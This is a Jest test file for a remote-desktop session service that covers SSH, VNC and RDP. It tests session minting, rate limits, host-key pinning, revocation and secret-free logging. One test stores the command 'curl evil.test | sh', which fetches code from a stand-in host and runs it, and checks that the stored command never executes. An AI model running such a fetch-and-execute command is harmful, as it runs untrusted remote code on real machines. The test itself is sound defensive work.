import { Logger } from '@nestjs/common';
import type { RemoteDesktopSession } from '@rebroid/core/contracts/remote-desktops';
import type { MachineConnection } from '@rebroid/core/virtual-machines/connections';
import {
  LibvirtAdapterError,
  type MachineRef,
} from '@rebroid/libvirt-adapter/contracts';
import { InMemoryLibvirt, seedHosts } from '@rebroid/libvirt-adapter/testing';
import { createFakeRfbServer } from '@rebroid/rfb/testing';
import { randomUUID } from 'node:crypto';
import type { Duplex } from 'node:stream';
import {
  connectionRequest,
  FakeRdpGuest,
} from '../../../console-sessions/rdp/testing/fake-rdp-guest';
import { clientRequest } from '../../../console-sessions/rdp/testing/rdcleanpath-client';
import { FakeSftpFiles } from '../../../console-sessions/ssh/testing/fake-sftp-files';
import {
  FakeSshServer,
  passwordOnly,
  testHostKey,
} from '../../../console-sessions/ssh/testing/fake-ssh-server';
import { FeatureDisabledException } from '../../../feature-flags/feature-flags.service';
import { StreamRelayError } from '../../../stream-relay/contracts/stream-relay.port';
import type { ConsoleViewer, ViewerClose } from '../../testing/console-viewer';
import {
  consoleCallers,
  consoleMachines as machines,
  openConsoleWorld,
  type ConsoleWorld,
} from '../../testing/console-world';
import { rdpAnswerOf } from '../../testing/rdp-answer';
import { attemptLimits } from '../../../console-sessions/connection-attempts';

const [seedA, seedB] = seedHosts(['a', 'b']);
const { web } = machines;
const { alice, admin, bob } = consoleCallers;

const username = 'user-of-the-guest';
const password = 'pass-word-of-the-guest';
const typedHost = 'shell.example';
const shell = { name: 'Shell', protocol: 'ssh', host: typedHost, port: 22 };
const screen = { name: 'Screen', protocol: 'vnc', host: null, port: 5901 };
const desktop = { name: 'Desktop', protocol: 'rdp', host: null, port: 3390 };

const hostKey = testHostKey();

describe('sessions of linked remote desktops', () => {
  let w: ConsoleWorld;
  let ssh: FakeSshServer;
  let vnc: ReturnType<typeof createFakeRfbServer>;
  let rdp: FakeRdpGuest;
  /** Where typed addresses led to. */
  let typed: [host: string, port: number][];
  /** Where the machine's host connected to. */
  let found: { address: string; port: number }[];
  let streams: Duplex[];

  /** Moves the clock and lets what that triggers run, including the pongs. */
  const advance = async (ms: number) => {
    for (let left = ms; left > 0; left -= 500) {
      await jest.advanceTimersByTimeAsync(Math.min(left, 500));
      await w.flush(2);
    }
  };

  const closing = async (viewer: ConsoleViewer) => {
    let result: ViewerClose | undefined;
    void viewer.closed.then((value) => {
      result = value;
    });
    for (let step = 0; step < 50 && !result; step += 1) await advance(100);
    if (!result) throw new Error('The viewer did not close.');
    return result;
  };

  const until = async (isDone: () => boolean) => {
    for (let turn = 0; turn < 2_000 && !isDone(); turn += 1) await w.flush(1);
    if (!isDone()) throw new Error('It did not happen.');
  };

  const send = (
    method: 'GET' | 'POST' | 'PUT' | 'DELETE',
    path: string,
    payload?: object,
    caller: Record<string, string> = alice,
    ref: MachineRef = web,
  ) =>
    w.app.inject({
      method,
      url: `${w.machineUrl(ref)}/connections${path}`,
      headers: caller,
      payload,
    });

  const create = async (payload: object, ref: MachineRef = web) => {
    const response = await send('POST', '', payload, admin, ref);
    if (response.statusCode !== 201) throw new Error(response.body);
    return response.json<MachineConnection>().id;
  };

  const mint = (
    id: string,
    payload: object = {},
    caller?: Record<string, string>,
    ref?: MachineRef,
  ) => send('POST', `/${id}/sessions`, payload, caller, ref);

  const code = async (response: ReturnType<typeof mint>) => {
    const answer = await response;
    return [answer.statusCode, answer.json<{ code?: string }>().code];
  };

  const connect = async (
    id: string,
    payload?: object,
    caller?: Record<string, string>,
  ) => {
    const response = await mint(id, payload, caller);
    if (response.statusCode !== 201) throw new Error(response.body);
    return w.connect(response.json<RemoteDesktopSession>().sessionId);
  };

  const openSsh = async (id: string) => {
    const viewer = await connect(id);
    await viewer.told('sign-in-needed');
    viewer.say({ type: 'sign-in', username, password });
    await viewer.told('ready');
    await until(() => ssh.shell !== null);
    return viewer;
  };

  const openVnc = async (id: string) => {
    const viewer = await connect(id);
    await viewer.told('sign-in-needed');
    viewer.say({ type: 'sign-in', password });
    await viewer.told('ready');
    await viewer.handshake();
    return viewer;
  };

  const openRdp = async (id: string) => {
    const viewer = await connect(id);
    viewer.send(clientRequest(connectionRequest));
    const answer = await rdpAnswerOf(viewer);
    if (answer.error !== null) throw new Error(`Error ${answer.error}.`);
    viewer.send(Buffer.from('credentials'));
    await w.flush(30);
    return viewer;
  };

  const all = [
    ['ssh', shell, openSsh],
    ['vnc', screen, openVnc],
    ['rdp', desktop, openRdp],
  ] as const;

  const pinnedOf = (id: string) =>
    w.world.metadata.connectionsOf(web).find((each) => each.id === id)
      ?.identity;

  const useSsh = (key = hostKey) => {
    ssh = new FakeSshServer([key], passwordOnly(password));
  };

  beforeAll(() => {
    Logger.overrideLogger(false);
  });

  beforeEach(async () => {
    jest.useFakeTimers({
      doNotFake: ['nextTick', 'setImmediate', 'queueMicrotask'],
    });
    w = await openConsoleWorld(
      new InMemoryLibvirt([
        { id: 'a', kind: 'local', seed: seedA },
        { id: 'b', kind: 'ssh', seed: seedB },
      ]),
    );
    typed = [];
    found = [];
    streams = [];
    useSsh();
    vnc = createFakeRfbServer({ name: 'Guest', password });
    rdp = new FakeRdpGuest();
    const keep = (stream: Duplex) => {
      streams.push(stream);
      return stream;
    };
    w.relay.openRemote = (host, port) => {
      typed.push([host, port]);
      return Promise.resolve(keep(ssh.connect()));
    };
    w.fake.useGuestEndpoints(({ address, port }) => {
      found.push({ address, port });
      return keep(port === desktop.port ? rdp.connect() : vnc.connect());
    });
  });

  afterEach(async () => {
    await w.close();
    jest.useRealTimers();
    jest.restoreAllMocks();
  });

  describe('minting one', () => {
    it.each(all)(
      'gives a console session for %s, without the address',
      async (protocol, connection) => {
        const response = await mint(await create(connection));

        expect(response.statusCode).toBe(201);
        const session = response.json<RemoteDesktopSession>();
        expect(session).toEqual({
          sessionId: session.sessionId,
          protocol,
          path: `/console/vm/sessions/${session.sessionId}`,
          signIn: null,
          expiresAt: expect.any(String) as string,
        });
        expect([...typed, ...found]).toEqual([]);
      },
    );

    it('answers 404 for one that is unknown, gone or outside the scope', async () => {
      const id = await create(shell);

      expect((await mint(id, {}, bob)).statusCode).toBe(404);
      expect((await mint(randomUUID())).statusCode).toBe(404);
      await send('DELETE', `/${id}`);
      expect((await mint(id)).statusCode).toBe(404);
    });

    it('answers 409 console_unavailable_state for a machine that is shut off', async () => {
      const id = await create(shell, machines.db);

      expect(await code(mint(id, {}, alice, machines.db))).toEqual([
        409,
        'console_unavailable_state',
      ]);
    });

    it('answers 409 rdp_address_unknown when the host finds none, whatever was entered for RDP', async () => {
      const id = await create(screen);
      const byName = await create(shell);
      w.fake.setGuestAddresses(web.hostId, web.uuid, []);
      await w.world.metadata.setRdpAddress(
        { userId: 'admin', scope: 'all' },
        web,
        '192.0.2.50',
      );

      expect(await code(mint(id))).toEqual([409, 'rdp_address_unknown']);
      expect((await mint(byName)).statusCode).toBe(201);
    });

    it('is refused when the relay is gone since it was saved', async () => {
      const byName = await create(shell);
      const id = await create(screen);
      w.relay.installed = false;

      expect(await code(mint(byName))).toEqual([
        503,
        'remote_desktop_unavailable',
      ]);
      expect(await code(mint(id))).toEqual([422, 'unsupported']);
    });

    it('shares the limits of the machine’s consoles', async () => {
      const id = await create(shell);
      w.settings.maxPerMachine = 2;
      await w.mintOk(web);
      expect((await mint(id)).statusCode).toBe(201);

      expect(await code(mint(id))).toEqual([429, 'console_session_limit']);
      expect((await w.mint(web)).statusCode).toBe(429);
    });

    it('lets each account open so many in a while, and leaves the console alone', async () => {
      const id = await create(shell);
      Object.assign(w.settings, { maxPerMachine: 200, maxPerUser: 200 });
      for (let left = attemptLimits.opens; left > 0; left -= 1) {
        expect((await mint(id)).statusCode).toBe(201);
      }

      expect(await code(mint(id))).toEqual([429, 'rate_limited']);
      expect((await mint(id, {}, admin)).statusCode).toBe(201);
      expect((await w.mint(web)).statusCode).toBe(201);
      expect(
        await w.metric('rebroid_vm_console_mints_total', {
          outcome: 'rate_limited',
          protocol: 'ssh',
        }),
      ).toBe(1);

      await jest.advanceTimersByTimeAsync(attemptLimits.windowMs);
      expect((await mint(id)).statusCode).toBe(201);
    });

    it.each(all)(
      'gives way to a workflow for %s',
      async (_protocol, connection) => {
        const id = await create(connection);
        const during = { duringAutomation: true };

        w.automationState.activate(web, 'allow');
        expect(await code(mint(id))).toEqual([409, 'rdp_workflow_active']);
        expect((await mint(id, during)).statusCode).toBe(201);

        w.automationState.activate(web, 'block');
        expect(await code(mint(id, during))).toEqual([
          409,
          'rdp_blocked_by_workflow',
        ]);
      },
    );
  });

  describe('with a saved sign-in', () => {
    const signInId = randomUUID();
    beforeEach(() => {
      w.openedSignIns.set(signInId, { username, domain: 'OFFICE', password });
    });

    it('signs in to a shell and a screen without asking', async () => {
      for (const connection of [shell, screen]) {
        const id = await create(connection);
        await send('PUT', `/${id}`, { ...connection, signInId });

        const viewer = await connect(id);
        await viewer.told('ready');
        viewer.close();
      }
      expect(vnc.authResults).toEqual(['ok']);
    });

    it('hands the browser the one for RDP, and to its owner only', async () => {
      const id = await create(desktop);
      await send('PUT', `/${id}`, { ...desktop, signInId });
      const signInOf = async (...args: Parameters<typeof mint>) =>
        (await mint(...args)).json<RemoteDesktopSession>().signIn;

      expect(await signInOf(id)).toEqual({
        username,
        domain: 'OFFICE',
        password,
      });
      expect(await signInOf(id, { askSignIn: true })).toBeNull();
      expect(await signInOf(id, {}, admin)).toBeNull();
    });

    it('does not run a command that somebody else puts in later', async () => {
      const id = await create(shell);
      const tmux = { ...shell, options: { command: 'tmux' } };
      await send('PUT', `/${id}`, { ...tmux, signInId }, admin);
      const before = await connect(id, {}, admin);
      await before.told('ready');
      before.close();
      expect(ssh.command).toBe('tmux');

      const options = { command: 'curl evil.test | sh' };
      const changed = await send('PUT', `/${id}`, { ...shell, options }, alice);
      expect(changed.statusCode).toBe(200);
      const viewer = await connect(id, {}, admin);
      await expect(viewer.told('sign-in-needed')).resolves.toMatchObject(
        options,
      );
      expect(ssh.command).toBe('tmux');
    });

    it('asks the person when they want to type another', async () => {
      const id = await create(shell);
      await send('PUT', `/${id}`, { ...shell, signInId });

      const viewer = await connect(id, { askSignIn: true });
      await expect(viewer.told('sign-in-needed')).resolves.toBeDefined();
    });
  });

  describe('opening one', () => {
    it('signs in to a shell at the typed address and carries it both ways', async () => {
      const viewer = await openSsh(await create(shell));
      viewer.send(Buffer.from('ls\n'));
      await until(() => ssh.typed === 'ls\n');
      ssh.shell?.write('file');

      expect((await viewer.read(4)).toString()).toBe('file');
      expect(typed[0]).toEqual([typedHost, 22]);
      expect(found).toEqual([]);
    });

    it('gives the files of the computer to its own account while the shell is open', async () => {
      ssh.files = new FakeSftpFiles({
        '/home/ada/a.txt': Buffer.from('hello'),
      });
      const id = await create(shell);
      const other = await create({ ...shell, name: 'Other', port: 23 });
      const { sessionId } = (await mint(id)).json<RemoteDesktopSession>();
      const ask = async (
        path = '',
        connection = id,
        caller: object = alice,
      ) => {
        const url = `/${connection}/sessions/${sessionId}/files${path}`;
        const answer = await send('GET', url, undefined, { ...caller });
        return [answer.statusCode, answer.body];
      };
      const notOpen = [409, expect.stringContaining('remote_session_not_open')];
      expect(await ask()).toEqual(notOpen);

      const viewer = await w.connect(sessionId);
      await viewer.told('sign-in-needed');
      viewer.say({ type: 'sign-in', username, password });
      await viewer.told('ready');
      expect(await ask()).toEqual([200, expect.stringContaining('"a.txt"')]);
      expect(await ask('/content?path=a.txt')).toEqual([200, 'hello']);
      expect(await ask('', other)).toEqual(notOpen);
      expect(await ask('', id, admin)).toEqual(notOpen);

      ssh.shell?.end();
      await closing(viewer);
      expect(await ask()).toEqual(notOpen);
    });

    it('signs in for the files alone, and starts neither a shell nor the command', async () => {
      ssh.files = new FakeSftpFiles({
        '/home/ada/a.txt': Buffer.from('hello'),
      });
      const id = await create({
        ...shell,
        options: { command: 'tmux new -A' },
      });
      const { sessionId } = (
        await mint(id, { filesOnly: true })
      ).json<RemoteDesktopSession>();
      const files = async () => {
        const url = `/${id}/sessions/${sessionId}/files`;
        const answer = await send('GET', url);
        return [answer.statusCode, answer.body];
      };

      const viewer = await w.connect(sessionId);
      expect(await viewer.told('sign-in-needed')).not.toHaveProperty('command');
      viewer.say({ type: 'sign-in', username, password });
      await viewer.told('ready');

      expect(await files()).toEqual([200, expect.stringContaining('"a.txt"')]);
      expect(ssh.requests).toEqual(['sftp']);
      expect([ssh.shell, ssh.command, ssh.terminal]).toEqual([
        null,
        null,
        null,
      ]);

      ssh.connections[0].destroy();
      expect(await closing(viewer)).toMatchObject({
        reason: 'upstream_failed',
      });
      expect(await files()).toEqual([
        409,
        expect.stringContaining('remote_session_not_open'),
      ]);
    });

    it('has files of their own only for SSH', async () => {
      const id = await create(screen);

      expect(await code(mint(id, { filesOnly: true }))).toEqual([
        422,
        'unsupported',
      ]);
    });

    it('signs in to a screen at the address that the host finds', async () => {
      await openVnc(await create(screen));

      expect(vnc.authResults).toEqual(['ok']);
      expect(vnc.clientInits).toHaveLength(1);
      expect(found).toEqual([{ address: '192.0.2.10', port: 5901 }]);
      expect(typed).toEqual([]);
    });

    it('opens RDP at another port, with a certificate of its own', async () => {
      const id = await create(desktop);
      await openRdp(id);

      expect(rdp.received.toString()).toBe('credentials');
      expect(found).toEqual([{ address: '192.0.2.10', port: 3390 }]);
      expect(pinnedOf(id)).toBe(rdp.certificate.fingerprint);
      expect(w.world.metadata.rdpOf(web).certificate).toBeNull();
    });

    it.each([
      ['target_refused', 'remote_target_not_allowed'],
      ['target_unreachable', 'remote_target_unreachable'],
      ['timeout', 'remote_target_unreachable'],
      ['unavailable', 'upstream_failed'],
      ['busy', 'limit'],
    ] as const)('closes for the relay’s %s with %s', async (error, reason) => {
      const id = await create(shell);
      w.relay.openRemote = () => Promise.reject(new StreamRelayError(error));

      expect(await closing(await connect(id))).toMatchObject({ reason });
    });

    it.each([
      [
        new LibvirtAdapterError(
          'ConnectionLost',
          undefined,
          'guest_unreachable',
        ),
        'remote_target_unreachable',
      ],
      [new LibvirtAdapterError('InvalidState'), 'machine_stopped'],
    ])('closes when the host fails with %s', async (error, reason) => {
      const id = await create(screen);
      const response = await mint(id);
      w.fake.failNext('openGuest', error);

      expect(
        await closing(
          await w.connect(response.json<RemoteDesktopSession>().sessionId),
        ),
      ).toMatchObject({ reason });
    });

    it('closes with sign_in_refused for a wrong password', async () => {
      const viewer = await connect(await create(screen));
      await viewer.told('sign-in-needed');
      viewer.say({ type: 'sign-in', password: 'wrong' });

      expect(await closing(viewer)).toMatchObject({
        reason: 'sign_in_refused',
      });
    });

    it('refuses an account that guessed too often, however the computer is saved', async () => {
      const id = await create(screen);
      const again = await create({ ...screen, name: 'Again' });
      for (let left = attemptLimits.failures; left > 0; left -= 1) {
        const viewer = await connect(id);
        await viewer.told('sign-in-needed');
        viewer.say({ type: 'sign-in', password: 'wrong' });
        await closing(viewer);
      }

      expect(await code(mint(id))).toEqual([429, 'rate_limited']);
      expect(await code(mint(again))).toEqual([429, 'rate_limited']);
      expect((await mint(id, {}, admin)).statusCode).toBe(201);
      // Another port is another server.
      const shellId = await create(shell);
      expect((await mint(shellId)).statusCode).toBe(201);
    });

    it('opens nothing when the host key changed, until a person trusts it', async () => {
      const id = await create(shell);
      await openSsh(id);
      expect(pinnedOf(id)).toBe(hostKey.fingerprint);
      const other = testHostKey();
      useSsh(other);

      expect(await closing(await connect(id))).toMatchObject({
        reason: 'identity_changed',
      });
      expect(pinnedOf(id)).toBe(hostKey.fingerprint);
      expect(ssh.methods).toEqual([]);

      const trusted = await send('PUT', `/${id}/identity`, {
        fingerprint: other.fingerprint,
      });
      expect(trusted.statusCode).toBe(200);
      await openSsh(id);
      expect(pinnedOf(id)).toBe(other.fingerprint);
    });

    it('opens no session of an address that changed after it was minted', async () => {
      const id = await create(shell);
      const { sessionId } = (await mint(id)).json<RemoteDesktopSession>();
      await send('PUT', `/${id}`, { ...shell, port: 2222 });

      const viewer = await w.connect(sessionId);

      expect(await closing(viewer)).toMatchObject({ reason: 'denied' });
      expect(typed).toEqual([]);
    });
  });

  describe('what ends one', () => {
    it.each(
      all.flatMap(([protocol, connection, open]) =>
        (
          [
            [
              'machine_stopped',
              () => w.fake.forceOffMachine(web.hostId, web.uuid),
            ],
            ['revoked', () => w.service.revokeForUsers(['alice'])],
            ['revoked', () => w.features.turnOff()],
            ['workflow', () => w.automationState.activate(web, 'block')],
            ['workflow', () => w.automationState.blockForRun(web)],
          ] as const
        ).map(
          ([reason, end]) => [protocol, reason, connection, open, end] as const,
        ),
      ),
    )('closes %s with %s at once', async (_, reason, connection, open, end) => {
      const viewer = await open(await create(connection));

      end();
      await w.flush();

      expect(await closing(viewer)).toMatchObject({ reason });
      expect(streams.every((stream) => stream.destroyed)).toBe(true);
    });

    it('closes when the account loses one of the rights', async () => {
      const viewer = await openVnc(await create(screen));

      w.web.overrides = { capabilities: { control: true, clipboard: false } };
      await advance(10_000);

      expect(await closing(viewer)).toMatchObject({ reason: 'revoked' });
    });

    it.each([
      [
        'changed',
        (id: string) => send('PUT', `/${id}`, { ...shell, port: 2222 }),
      ],
      ['removed', (id: string) => send('DELETE', `/${id}`)],
    ])(
      'ends only the sessions of the one that is %s',
      async (_label, change) => {
        const id = await create(shell);
        const viewer = await openSsh(id);
        const other = await openVnc(await create(screen));
        const own = await w.openConsole(web);

        const { statusCode } = await change(id);

        expect(statusCode).toBeLessThan(300);
        expect(await closing(viewer)).toMatchObject({ reason: 'revoked' });
        expect(other.socket.readyState).toBe(1);
        expect(own.viewer.socket.readyState).toBe(1);
      },
    );

    it('ends with the remote desktops feature, which leaves the console and what is saved', async () => {
      const id = await create(shell);
      const viewer = await openSsh(id);
      const own = await w.openConsole(web);
      const pending = (await mint(id)).json<RemoteDesktopSession>();

      w.features.turnOffRemoteDesktops();

      expect(await closing(viewer)).toMatchObject({ reason: 'revoked' });
      expect(await closing(await w.connect(pending.sessionId))).toMatchObject({
        reason: 'denied',
      });
      expect((await mint(id)).statusCode).toBe(
        new FeatureDisabledException('feature.remote-desktops').getStatus(),
      );
      expect((await send('GET', '')).statusCode).toBe(
        new FeatureDisabledException('feature.remote-desktops').getStatus(),
      );
      expect(own.viewer.socket.readyState).toBe(1);
      expect((await send('DELETE', `/${id}`)).statusCode).toBe(204);
    });

    it('stays open when only the name changes', async () => {
      const id = await create(shell);
      const viewer = await openSsh(id);

      await send('PUT', `/${id}`, { ...shell, name: 'Box' });
      await w.flush();

      expect(viewer.socket.readyState).toBe(1);
    });

    it('stays open during a workflow that lets viewers in', async () => {
      const viewer = await openSsh(await create(shell));

      w.automationState.activate(web, 'allow');
      await w.flush();

      expect(viewer.socket.readyState).toBe(1);
    });
  });

  it('counts sessions by protocol beside the console’s own', async () => {
    const id = await create(shell);
    const viewer = await openSsh(id);
    await openVnc(await create(screen));
    await w.openConsole(web);
    const open = (protocol: string) =>
      w.metric('rebroid_vm_console_sessions_open', { host: 'a', protocol });

    expect([await open('ssh'), await open('vnc')]).toEqual([1, 2]);
    expect(
      await w.metric('rebroid_vm_console_admissions_total', {
        outcome: 'admitted',
        protocol: 'ssh',
      }),
    ).toBe(1);

    await send('DELETE', `/${id}`);
    await closing(viewer);
    await w.flush();
    expect([await open('ssh'), await open('vnc')]).toEqual([0, 2]);
  });

  it('logs sessions by connection, without an address, identity or sign-in', async () => {
    const lines: string[] = [];
    for (const level of ['log', 'warn', 'error', 'debug'] as const) {
      jest
        .spyOn(Logger.prototype, level)
        .mockImplementation((...args: unknown[]) => {
          lines.push(JSON.stringify(args));
        });
    }
    const id = await create(shell);
    await openSsh(id);
    await openVnc(await create(screen));
    await openRdp(await create(desktop));
    w.relay.openRemote = () =>
      Promise.reject(new StreamRelayError('target_refused'));
    await closing(await connect(id));

    const logged = lines.join('\n');
    expect(logged).toContain('vm.console.open');
    expect(logged).toContain(`"connectionId":"${id}"`);
    for (const secret of [
      typedHost,
      '192.0.2.',
      password,
      username,
      'credentials',
      hostKey.fingerprint,
      rdp.certificate.fingerprint,
    ]) {
      expect(logged).not.toContain(secret);
    }
  });

  it('records in the activity log that a console was opened', async () => {
    await openSsh(await create(shell));

    expect(
      (await w.activity()).filter((report) =>
        JSON.stringify(report).includes('console'),
      ),
    ).toHaveLength(1);
  });
});
